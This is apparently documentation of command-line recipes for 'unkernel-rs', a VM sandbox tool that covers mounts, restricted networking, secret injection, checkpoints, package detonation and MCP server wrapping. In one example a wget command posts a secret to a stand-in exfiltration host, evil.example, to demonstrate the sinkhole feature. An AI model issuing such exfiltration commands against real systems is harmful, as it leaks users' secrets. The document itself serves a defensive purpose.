# CLI Examples (`unkernel-rs`)

Progressive recipes from basic command execution to checkpoints, OCI images, malware detonation, and MCP sandboxing.

## 1. Basic Command Execution & Interactive Shell

```bash
# Check host readiness, cache, and Landlock ABI
unkernel-rs doctor

# Run a single command inside an air-gapped Alpine Linux 7.x VM
unkernel-rs exec -- uname -a

# Run a shell pipeline with custom environment variables and working directory
unkernel-rs exec -e GREETING=hello -w /tmp -- sh -c 'echo "$GREETING from $(hostname)"'

# Run as isolated guest root (never touches host root)
unkernel-rs exec -u root -- id

# Open an interactive PTY shell
unkernel-rs shell

# Boot Debian (raise RAM above the 128 MiB default for apt/dpkg)
unkernel-rs shell --distro debian --mem 512
```

Pass `--json` to `exec` for machine-readable output (`stdout`, `stderr`, `exit_code`, timings, and diffs).

## 2. Mounting Host Folders (`:ro`, `:rw`, `:cow`)

```bash
# Read-only mount
unkernel-rs exec --sandbox -m ./repo:/work:ro -- ls -la /work

# Safe draft-mode (:cow) mount — edits stay in memory, previewed as unified diff
unkernel-rs exec --sandbox -m ./repo:/work:cow --show-diff -- \
  sh -c 'echo "draft note" >> /work/README.md'

# Commit :cow changes back to ./repo ONLY if the command exits 0
unkernel-rs exec --sandbox -m ./repo:/work:cow --commit-cow -- \
  sh -c 'pytest /work && touch /work/.verified'

# Direct read-write mount (grows dynamically with host storage)
unkernel-rs exec -m ./data:/data:rw -- sh -c 'date > /data/last-run.txt'
```

## 3. Opt-In Networking, Port Forwarding & Host-Side Secrets

```bash
# Restrict outbound DNS + HTTPS strictly to allowed domains (implies --net; LAN/SSRF blocked)
unkernel-rs exec --sandbox --allow-host api.github.com -- \
  sh -c 'wget -qO- https://api.github.com/zen'

# Forward host 127.0.0.1:8080 into guest port 8000 (keeps outbound egress blocked unless --net is set)
unkernel-rs exec -p 127.0.0.1:8080:8000 -- sh -c 'busybox httpd -f -p 8000'

# Host-side secret injection (guest only sees UK_SECRET_* placeholder; scrubbed from responses)
unkernel-rs exec --sandbox --secret GITHUB_TOKEN@api.github.com -- \
  sh -c 'wget -qO- --header="Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/user'
```

## 4. Docker / OCI Images & Cache Management

```bash
# Pull & run any linux/arm64 OCI image without a Docker daemon
unkernel-rs exec --net --image alpine:3.21 -- cat /etc/os-release
unkernel-rs exec --net --image python:3.13-alpine -- python3 -c 'print(6 * 7)'

# Inspect cached distro images, OCI blobs, kernels, and .cwasm files
unkernel-rs cache status

# Clear downloaded distro + OCI images (keeps compiled .cwasm & snapshots/ intact)
unkernel-rs cache clear --dry-run
unkernel-rs cache clear
```

## 5. Warm Checkpoints (`--from`), `join`, Sinkhole & Forensics

```bash
# Warm-checkpoint once, then restore in ~40 ms into exec / serve / shell / wrap-mcp / join
unkernel-rs checkpoint -o warm.ukram -- sh -c 'echo ready > /tmp/state.txt'
unkernel-rs exec --from warm.ukram -- cat /tmp/state.txt

# Save upstream KWSNAP1 format (portable across desktop and Android)
unkernel-rs checkpoint -o warm.kwsnap -- sh -c 'echo portable > /tmp/state.txt'

# Bridge host stdio directly to a pre-warmed vsock listener inside a checkpoint
unkernel-rs join --from warm.ukram --port 900

# Zero-egress 200-OK sinkhole + virtual clock fast-forward + audit log
unkernel-rs exec --sinkhole --time-warp --audit-file audit.jsonl -- \
  sh -c 'wget -qO- --post-data="secret=123" https://evil.example/exfil'

# Detonate & score an untrusted npm/pip/apk package (exits 2 on suspicious behavior)
unkernel-rs audit-pkg --ecosystem npm lodash --json

# Record a live-RAM timeline and diff two steps offline
unkernel-rs serve --timeline ./tl --timeline-max-steps 10 --timeline-max-mb 64
unkernel-rs replay ./tl diff-ram 0 1 --json
```

## 6. Sandboxing Third-Party MCP Servers (`wrap-mcp`)

```json
{
  "mcpServers": {
    "sandboxed-fs": {
      "command": "unkernel-rs",
      "args": [
        "wrap-mcp", "--mount", "./repo:/workspace:cow", "--allow-host", "api.github.com",
        "--", "npx", "-y", "@modelcontextprotocol/server-filesystem", "/workspace"
      ]
    }
  }
}
```

See the full flag table in [CLI Reference](cli.md).
